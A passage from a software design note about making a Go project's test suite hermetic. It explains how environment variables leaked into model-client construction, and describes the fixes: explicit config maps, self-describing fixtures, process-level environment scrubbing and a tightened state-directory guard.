honour, because for most of this project's life the environment was read in **two**
places: the tier, and a set of `def` arguments inside `model.NewSushi` that consulted it
from *below* the stored settings. The second channel is why four `host` tests could be
green for weeks without ever naming a model — `testConfig` returns the shipped
`mini.yaml`, which deliberately names none, and the assembly succeeded because one
developer's shell happened to export `MINI_MODEL_NAME`. On a clean machine those tests
fail. Nothing was wrong with the tests' logic; the code they exercised was reading
somewhere the design does not mention.

Three consequences, all of which landed in `5ca5fe5`:

- **A model client takes a map.** `NewSushi` reads the map it is handed. Environment
  enters at resolution, once, in the order §10.1 fixes. `config.FirstEnv` has no callers
  and is deleted.
- **A test's fixture states what it needs.** `host.testConfig` names a model, because a
  fixture that inherits one is measuring the operator's checkout. It also points
  `base_url` at a discard port rather than at `localhost:1234`, where a real sushi may be
  listening — an assembly that quietly queries a live server changes shape depending on
  whether somebody's model is running, which is the same class of bug one level up.
- **Hermeticity is enforced at the process, not per test.** `internal/testenv` scrubs the
  declared variables in a `TestMain` for every package that could read them, and
  `cmd/mini` redirects the state directories wholesale. Per-test `t.Setenv` is still how
  a test *wants* a variable, which keeps the dependency visible in the test that has it.
  The alternative — remembering to scrub in each of ~90 tests — fails the first time
  someone adds a variable and a test.

The guard on `windowRun` changed shape along the way, and the reason is instructive. It
was "refuse to run unless `MINI_STATE_DIR` is set", written after a test seeded
`model.api_key` and an endpoint into the real `~/.mini/sessions.db` and migrated the real
`.env` — that file is now `.env.migrated` on this machine, and the mistake was mine,
introduced when a rewrite dropped the test's `miniEnv(t)`. With `TestMain` sandboxing the
state directories, the variable is *always* set, so that guard could never fire again
while still reading like protection. It now asserts the thing that matters: the store
file being opened is under a temporary directory.

**Verification that means something**: the suite is green as-is, green with the
variables unset, and green with them poisoned to values that would change behaviour if
anything read them. The last run is the only one that proves the point. A suite that
passes only in a clean environment has been *arranged*, not fixed; one that passes in a
hostile environment is not reading it.
